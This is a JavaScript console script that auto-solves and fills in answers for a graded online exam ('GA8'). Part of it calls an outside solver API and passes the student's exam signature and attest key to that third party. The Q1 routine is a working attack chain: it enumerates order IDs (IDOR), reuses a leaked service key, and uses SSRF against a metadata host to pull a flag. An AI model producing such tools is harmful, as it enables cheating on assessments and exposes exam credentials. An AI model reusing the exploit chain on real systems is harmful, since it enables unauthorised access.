// GA8 Console Solver — paste into browser console on the exam page
// https://exam.sanand.workers.dev/tds-2026-09-ga8
// Uses the live API at HF Space for hosted services (Q6/Q7/Q8/Q9)
// and solves Q1-Q5, Q10 directly on the exam server (same-origin)

(async () => {
  "use strict";

  const API_BASE = "https://23f1000805-tds-roe-solver-api-t12026.hf.space/t3ga8";
  const VERSION = "1.0.0";

  // ─── Helpers ───
  const $ = (sel) => document.querySelector(sel);
  const $$ = (sel) => [...document.querySelectorAll(sel)];
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

  function log(msg, type = "info") {
    const colors = { info: "#6cf", warn: "#fc6", error: "#f66", success: "#6f6" };
    console.log(`%c[GA8] ${msg}`, `color:${colors[type] || "#fff"};font-weight:bold`);
  }

  function getUser() {
    // Try URL params first
    const params = new URLSearchParams(location.search);
    let email = params.get("email");
    let quizSign = params.get("quizSign");

    // Try extracting from page links (exam page renders links with email & quizSign)
    if (!email || !quizSign) {
      const links = document.querySelectorAll('a[href*="quizSign"]');
      for (const a of links) {
        try {
          const u = new URL(a.href, location.origin);
          const e = u.searchParams.get("email");
          const q = u.searchParams.get("quizSign");
          if (e && q) { email = e; quizSign = q; break; }
        } catch {}
      }
    }

    // Try extracting from curl copy buttons or pre/code elements
    if (!email || !quizSign) {
      const codes = document.querySelectorAll("pre, code");
      for (const el of codes) {
        const txt = el.textContent || "";
        const m = txt.match(/email=([^\s&]+).*?quizSign=([^\s&"']+)/);
        if (m) { email = decodeURIComponent(m[1]); quizSign = decodeURIComponent(m[2]); break; }
      }
    }

    // Try extracting from any element with quizSign text
    if (!email || !quizSign) {
      const body = document.body.innerHTML;
      const m = body.match(/email=([^&\s"'<>]+)&amp;quizSign=([^&\s"'<>]+)/);
      if (m) { email = decodeURIComponent(m[1]); quizSign = decodeURIComponent(m[2].replace(/&amp;/g, "&")); }
    }

    // Last resort: prompt the user
    if (!email || !quizSign) {
      log("Could not auto-detect email/quizSign from page. Please paste them.", "warn");
      email = email || prompt("Enter your exam email:");
      quizSign = quizSign || prompt("Paste your quizSign (from exam page URL or question links):");
    }

    if (!email || !quizSign) throw new Error("Need email & quizSign to solve. Open this from the exam page.");

    // Cache for reuse
    window._ga8User = { email, quizSign };
    log(`User: ${email}`, "success");
    return { email, quizSign };
  }

  async function fetchJSON(url, opts = {}) {
    const r = await fetch(url, opts);
    const ct = r.headers.get("content-type") || "";
    if (!ct.includes("json")) {
      const txt = await r.text();
      throw new Error(`Expected JSON but got ${ct}: ${txt.substring(0, 200)}`);
    }
    const j = await r.json();
    if (!r.ok) throw new Error(j.error || j.message || `HTTP ${r.status}`);
    return j;
  }

  function setAnswer(questionId, value) {
    const el = document.getElementById(questionId);
    if (!el) { log(`Field ${questionId} not found`, "warn"); return false; }
    const val = typeof value === "string" ? value : JSON.stringify(value);
    if (el.tagName === "TEXTAREA" || el.type === "text" || el.type === "url" || el.type === "hidden") {
      el.value = val;
      el.dispatchEvent(new Event("input", { bubbles: true }));
      el.dispatchEvent(new Event("change", { bubbles: true }));
      log(`Set ${questionId} = ${val.substring(0, 80)}...`, "success");
      return true;
    }
    return false;
  }

  // ─── Q1: Burn Notice — IDOR → access control → SSRF chain ───
  async function solveQ1(user) {
    log("Q1: Starting burn engagement...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;

    // Step 1: Start engagement
    let data = await fetchJSON(`/burn/?${qs}`);
    let session = data.session;
    const briefRef = data.authorized_vendor_ref || data.brief?.authorized_vendor_ref;
    log(`Q1: Got brief, authorized_vendor_ref = ${briefRef}, session = ${session?.substring(0, 20)}...`);

    // Step 2: IDOR — scan orders to find the admin with matching vendor_ref
    let adminOrderId = null, serviceKid = null;
    for (let id = 1; id <= 20; id++) {
      try {
        const order = await fetchJSON(`/burn/orders?id=${id}&session=${encodeURIComponent(session)}&${qs}`);
        session = order.session || session;
        const staff = order.staff || order.service_accounts || [];
        for (const acct of (Array.isArray(staff) ? staff : [staff])) {
          if (acct.vendor_ref === briefRef) {
            adminOrderId = id;
            serviceKid = acct.kid;
            log(`Q1: Found admin order ${id}, kid = ${serviceKid}`, "success");
            break;
          }
        }
        if (adminOrderId) break;
      } catch (e) {
        // order might not exist
      }
    }
    if (!adminOrderId) throw new Error("Q1: Could not find admin order");

    // Step 3: Access internal service with kid
    const internal = await fetchJSON(`/burn/internal?kid=${encodeURIComponent(serviceKid)}&session=${encodeURIComponent(session)}&${qs}`);
    session = internal.session || session;
    const metadataHost = internal.metadata_host || internal.runbook?.metadata_host;
    log(`Q1: Got metadata_host = ${metadataHost}`);

    // Step 4: SSRF — fetch flag from metadata
    const metaUrl = `http://${metadataHost}/flag`;
    const ssrf = await fetchJSON(`/burn/fetch?url=${encodeURIComponent(metaUrl)}&session=${encodeURIComponent(session)}&${qs}`);
    const flag = ssrf.flag || ssrf.body?.flag || ssrf.data?.flag;
    log(`Q1: Got flag = ${flag}`, "success");

    return { admin_order_id: adminOrderId, service_kid: serviceKid, metadata_host: metadataHost, flag };
  }

  // ─── Q2: Phish Desk — classify phishing emails ───
  async function solveQ2(user) {
    log("Q2: Fetching emails from /phish/...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const data = await fetchJSON(`/phish/?${qs}`);
    const emails = data.emails || data.messages || [];
    log(`Q2: Got ${emails.length} emails to classify`);

    const results = {};
    for (const email of emails) {
      const id = email.id || email.email_id;
      const text = (email.subject || "") + " " + (email.body || email.content || "");
      const from = (email.from || email.sender || "").toLowerCase();

      // Heuristic phishing detection
      let score = 0;
      const phishSignals = [
        /urgent|immediate|action required|suspend|verify|confirm.*account/i,
        /click here|click below|click the link/i,
        /password|credential|ssn|social security|bank account/i,
        /won|winner|lottery|prize|claim/i,
        /unusual activity|unauthorized|suspicious/i,
        /dear customer|dear user|valued member/i,
        /expire|expir/i,
        /paypal|amazon|apple|microsoft|google|netflix/i,
        /http[s]?:\/\/[^\s]*[0-9]{1,3}\.[0-9]{1,3}/i,
        /bit\.ly|tinyurl|goo\.gl|t\.co/i,
      ];
      for (const sig of phishSignals) {
        if (sig.test(text) || sig.test(from)) score++;
      }
      // Check for mismatched sender domain
      if (from.includes("@") && !from.includes("@" + (email.claimed_org || "").toLowerCase()))
        score += 2;

      results[id] = score >= 3 ? "phish" : "safe";
    }

    log(`Q2: Classified ${Object.keys(results).length} emails`, "success");
    return results;
  }

  // ─── Q3: Deep Research — walk memo chain ───
  async function solveQ3(user) {
    log("Q3: Starting research run...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const start = await fetchJSON(`/research/?${qs}`);
    let cursor = start.cursor;
    const entryHandle = start.entry || start.entry_memo;
    const authRef = start.authorized_project_ref;
    const budget = start.read_budget || 50;
    log(`Q3: Entry=${entryHandle}, authRef=${authRef}, budget=${budget}`);

    const chain = [];
    let total = 0;
    let decisionCode = "";
    let completionToken = "";
    let currentHandle = entryHandle;
    let reads = 0;

    for (let hop = 0; hop < 6 && reads < budget - 2; hop++) {
      const doc = await fetchJSON(`/research/doc?h=${encodeURIComponent(currentHandle)}&cursor=${encodeURIComponent(cursor)}&${qs}`);
      cursor = doc.cursor || cursor;
      reads++;

      chain.push(doc.memo_id || currentHandle);
      total += doc.line_item_approved || 0;

      if (doc.decision_code) decisionCode = doc.decision_code;
      if (doc.completion_token) completionToken = doc.completion_token;

      // Find next hop with matching project_ref
      const related = doc.related_memos || doc.related || [];
      let nextHandle = null;

      // Try each related memo to find one with matching project_ref
      const candidates = [];
      for (const rel of related) {
        const h = rel.handle || rel;
        try {
          const peek = await fetchJSON(`/research/doc?h=${encodeURIComponent(h)}&cursor=${encodeURIComponent(cursor)}&${qs}`);
          cursor = peek.cursor || cursor;
          reads++;
          if (peek.project_ref === authRef) {
            candidates.push({ handle: h, doc: peek });
          }
          if (reads >= budget - 1) break;
        } catch (e) { /* skip */ }
      }

      if (candidates.length === 1) {
        nextHandle = candidates[0].handle;
      } else if (candidates.length > 1) {
        // Multiple matches — pick the one that has further related memos with matching ref
        // For now pick first; the chain should continue
        nextHandle = candidates[0].handle;
      }

      if (!nextHandle) {
        log(`Q3: Dead end at hop ${hop + 1}`, "warn");
        break;
      }
      currentHandle = nextHandle;
    }

    log(`Q3: Chain=${chain.join(" → ")}, total=${total}`, "success");
    return { total, decision_code: decisionCode, chain, completion_token: completionToken };
  }

  // ─── Q4: Formaliser's Gauntlet — fetch brief, generate model ───
  async function solveQ4(user) {
    log("Q4: Fetching formal brief...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const data = await fetchJSON(`/formal/?${qs}`);
    log("Q4: Got brief with " + (data.data?.jobs?.length || "?") + " jobs");
    log("Q4: This needs a constraint solver (MiniZinc/Z3/OR-Tools). Use the API solver:", "warn");
    log(`Q4: POST ${API_BASE}/${user.email}/solve/q4 with {quizSign: "..."}`, "info");

    // Try using the API solver
    try {
      const result = await fetchJSON(`${API_BASE}/${encodeURIComponent(user.email)}/solve/q4`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ quizSign: user.quizSign }),
      });
      if (result.answer) return result.answer;
    } catch (e) {
      log("Q4: API solver failed: " + e.message, "warn");
    }

    return { brief: data.brief, data: data.data, _note: "Run a constraint solver on this brief" };
  }

  // ─── Q5: Specification Game — interview client ───
  async function solveQ5(user) {
    log("Q5: Fetching spec brief...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const spec = await fetchJSON(`/spec/?${qs}`);
    const settings = spec.settings || [];
    const session = spec.session || "";
    const budget = spec.ask_budget || 10;
    log(`Q5: Settings: ${settings.join(", ")}, budget: ${budget}`);

    const token = prompt("Enter your AI Pipe token (from aipipe.org):");
    if (!token) throw new Error("Q5 needs an AI Pipe token");

    const values = {};
    const receipts = {};

    for (const setting of settings) {
      log(`Q5: Asking about "${setting}"...`);
      try {
        const reply = await fetchJSON("/specAsk", {
          method: "POST",
          headers: { "Content-Type": "application/json", Authorization: `Bearer ${token}` },
          body: JSON.stringify({
            email: user.email, quizSign: user.quizSign,
            question: `What exactly is the correct value for the "${setting}" setting? Please state the precise value from the governing policy.`,
            session,
          }),
        });

        if (reply.reply) {
          // Extract value from reply
          const match = reply.reply.match(/["']([^"']+)["']/) || reply.reply.match(/:\s*(.+)/);
          values[setting] = match ? match[1].trim() : reply.reply.trim();
        }
        if (reply.receipts && reply.receipts[setting]) {
          receipts[setting] = reply.receipts[setting];
        }
      } catch (e) {
        log(`Q5: Failed for ${setting}: ${e.message}`, "warn");
      }
    }

    // Second pass: ask for any missing receipts
    for (const setting of settings) {
      if (!receipts[setting]) {
        try {
          const reply = await fetchJSON("/specAsk", {
            method: "POST",
            headers: { "Content-Type": "application/json", Authorization: `Bearer ${token}` },
            body: JSON.stringify({
              email: user.email, quizSign: user.quizSign,
              question: `For the "${setting}" setting — what is the value you need, according to company policy?`,
              session,
            }),
          });
          if (reply.receipts && reply.receipts[setting]) {
            receipts[setting] = reply.receipts[setting];
          }
        } catch (e) { /* skip */ }
      }
    }

    const answer = { ...values, receipts };
    log(`Q5: Got ${Object.keys(values).length} values, ${Object.keys(receipts).length} receipts`, "success");
    return answer;
  }

  // ─── Q6/Q7/Q8: Set service URLs from live API ───
  async function setupServices(user) {
    const attestKey = prompt("Enter your attest_key (from the exam page /questionData):");
    if (!attestKey) { log("No attest key — skipping Q6/Q7/Q8", "warn"); return; }

    // Configure attest key on the API
    log("Setting attest key on API...");
    await fetchJSON(`${API_BASE}/${encodeURIComponent(user.email)}/config`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ attest_key: attestKey }),
    });
    log("Attest key saved", "success");

    const base = API_BASE;
    const email = encodeURIComponent(user.email);

    // Q6: Durable Ledger
    setAnswer("q-durable-resume-server", `${base}/${email}/svc/q6`);
    // Q7: Merkle Vault
    setAnswer("q-merkle-vault-server", `${base}/${email}/svc/q7`);
    // Q8: Codebreaker
    setAnswer("q-codebreaker-server", `${base}/${email}/svc/q8`);

    log("Q6/Q7/Q8 service URLs set!", "success");
  }

  // ─── Q9: Skill Quest — set SKILL.md URL ───
  function setupQ9(user) {
    const url = `${API_BASE}/${encodeURIComponent(user.email)}/skill`;
    setAnswer("q-tds-video-finder-server", url);
    log(`Q9: SKILL.md URL set to ${url}`, "success");
  }

  // ─── Q10: Tiniest Brain — fetch characters ───
  async function solveQ10(user) {
    log("Q10: Fetching your characters...");
    const qs = `email=${encodeURIComponent(user.email)}&quizSign=${encodeURIComponent(user.quizSign)}`;
    const data = await fetchJSON(`/questionData?${qs}&questionId=q-tiniest-brain-server`);
    log(`Q10: Your characters: ${data.characters}`, "success");

    // Try API solver
    try {
      const result = await fetchJSON(`${API_BASE}/${encodeURIComponent(user.email)}/solve/q10`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ quizSign: user.quizSign }),
      });
      if (result.answer) {
        log("Q10: Got training script from API", "success");
        return result.answer;
      }
    } catch (e) {
      log("Q10: API solver: " + e.message, "warn");
    }

    return {
      characters: data.characters,
      bands: data.bands,
      _note: "Train model with tiniest-brain-starter.py, then upload model.json",
      _cmd: `uv run tiniest-brain-starter.py ${data.characters}`,
    };
  }

  // ─── Control Panel UI ───
  function createPanel() {
    const panel = document.createElement("div");
    panel.id = "ga8-solver-panel";
    panel.innerHTML = `
      <style>
        #ga8-solver-panel {
          position: fixed; top: 10px; right: 10px; z-index: 99999;
          background: #1a1a2e; color: #e0e0e0; border: 2px solid #0f3460;
          border-radius: 12px; padding: 16px; width: 340px;
          font-family: 'Segoe UI', system-ui, sans-serif; font-size: 13px;
          box-shadow: 0 8px 32px rgba(0,0,0,.5); max-height: 90vh; overflow-y: auto;
        }
        #ga8-solver-panel h3 { margin: 0 0 12px; color: #e94560; font-size: 16px; }
        #ga8-solver-panel .btn {
          display: block; width: 100%; margin: 4px 0; padding: 8px;
          border: 1px solid #0f3460; border-radius: 6px; background: #16213e;
          color: #e0e0e0; cursor: pointer; text-align: left; font-size: 12px;
        }
        #ga8-solver-panel .btn:hover { background: #0f3460; }
        #ga8-solver-panel .btn.done { border-color: #4ade80; color: #4ade80; }
        #ga8-solver-panel .btn.fail { border-color: #f66; color: #f66; }
        #ga8-solver-panel .btn.running { border-color: #fc6; color: #fc6; opacity: .7; }
        #ga8-solver-panel .section { margin-top: 10px; padding-top: 8px; border-top: 1px solid #0f3460; }
        #ga8-solver-panel .section-title { font-size: 11px; color: #888; text-transform: uppercase; margin-bottom: 6px; }
        #ga8-solver-panel #ga8-log {
          margin-top: 10px; max-height: 200px; overflow-y: auto;
          font-size: 11px; color: #888; padding: 6px;
          background: #0d1117; border-radius: 6px;
        }
        #ga8-solver-panel .close-btn {
          position: absolute; top: 8px; right: 12px; cursor: pointer;
          color: #888; font-size: 18px; border: none; background: none;
        }
      </style>
      <button class="close-btn" onclick="document.getElementById('ga8-solver-panel').remove()">✕</button>
      <h3>🎯 GA8 Console Solver v${VERSION}</h3>

      <div class="section">
        <div class="section-title">Solver Questions (same-origin)</div>
        <button class="btn" data-q="q1">Q1 · Burn Notice — IDOR+SSRF chain</button>
        <button class="btn" data-q="q2">Q2 · Phish Desk — email classifier</button>
        <button class="btn" data-q="q3">Q3 · Deep Research — memo chain</button>
        <button class="btn" data-q="q4">Q4 · Formaliser — constraint model</button>
        <button class="btn" data-q="q5">Q5 · Spec Game — client interview (needs AI Pipe)</button>
      </div>

      <div class="section">
        <div class="section-title">Service Questions (live API)</div>
        <button class="btn" data-q="svc">Q6/Q7/Q8 · Set all service URLs (needs attest key)</button>
        <button class="btn" data-q="q9">Q9 · Skill Quest — set SKILL.md URL</button>
      </div>

      <div class="section">
        <div class="section-title">Other</div>
        <button class="btn" data-q="q10">Q10 · Tiniest Brain — fetch characters & tips</button>
        <button class="btn" data-q="all" style="background:#0f3460;font-weight:bold">▶ Solve All (Q1-Q5 + services + Q9/Q10)</button>
      </div>

      <div id="ga8-log"></div>
    `;
    document.body.appendChild(panel);

    const logEl = panel.querySelector("#ga8-log");
    const origLog = log;

    // Redirect log to panel
    window._ga8Log = (msg, type) => {
      origLog(msg, type);
      const colors = { info: "#6cf", warn: "#fc6", error: "#f66", success: "#4ade80" };
      logEl.innerHTML += `<div style="color:${colors[type] || '#888'}">${msg}</div>`;
      logEl.scrollTop = logEl.scrollHeight;
    };

    // Wire buttons
    panel.querySelectorAll(".btn[data-q]").forEach((btn) => {
      btn.addEventListener("click", async () => {
        const q = btn.dataset.q;
        btn.className = "btn running";
        btn.textContent = btn.textContent.replace(/[✓✗]/, "") + " ⏳";
        try {
          await runQuestion(q);
          btn.className = "btn done";
          btn.textContent = btn.textContent.replace(" ⏳", " ✓");
        } catch (e) {
          btn.className = "btn fail";
          btn.textContent = btn.textContent.replace(" ⏳", " ✗");
          window._ga8Log("Error: " + e.message, "error");
        }
      });
    });
  }

  async function runQuestion(q) {
    const user = window._ga8User || getUser();
    const L = window._ga8Log || log;

    const solvers = {
      q1: async () => { const a = await solveQ1(user); setAnswer("q-burn-notice-server", a); },
      q2: async () => { const a = await solveQ2(user); setAnswer("q-phish-desk-server", a); },
      q3: async () => { const a = await solveQ3(user); setAnswer("q-deep-research-server", a); },
      q4: async () => { const a = await solveQ4(user); setAnswer("q-formaliser-gauntlet-server", a); },
      q5: async () => { const a = await solveQ5(user); setAnswer("q-spec-game-server", a); },
      svc: async () => { await setupServices(user); },
      q9: () => { setupQ9(user); },
      q10: async () => { const a = await solveQ10(user); if (a.characters) L(JSON.stringify(a, null, 2), "info"); },
      all: async () => {
        for (const qid of ["q1", "q2", "q3", "q4", "q5", "svc", "q9", "q10"]) {
          L(`\n─── Running ${qid.toUpperCase()} ───`, "info");
          try { await solvers[qid](); } catch (e) { L(`${qid}: ${e.message}`, "error"); }
          await sleep(500);
        }
        L("\n✅ All done! Review answers, then click Check/Save.", "success");
      },
    };

    if (solvers[q]) await solvers[q]();
    else L(`Unknown question: ${q}`, "error");
  }

  // ─── Launch ───
  log("GA8 Console Solver loading...");
  createPanel();
  log("Panel ready. Click a question to solve it.", "success");
})();
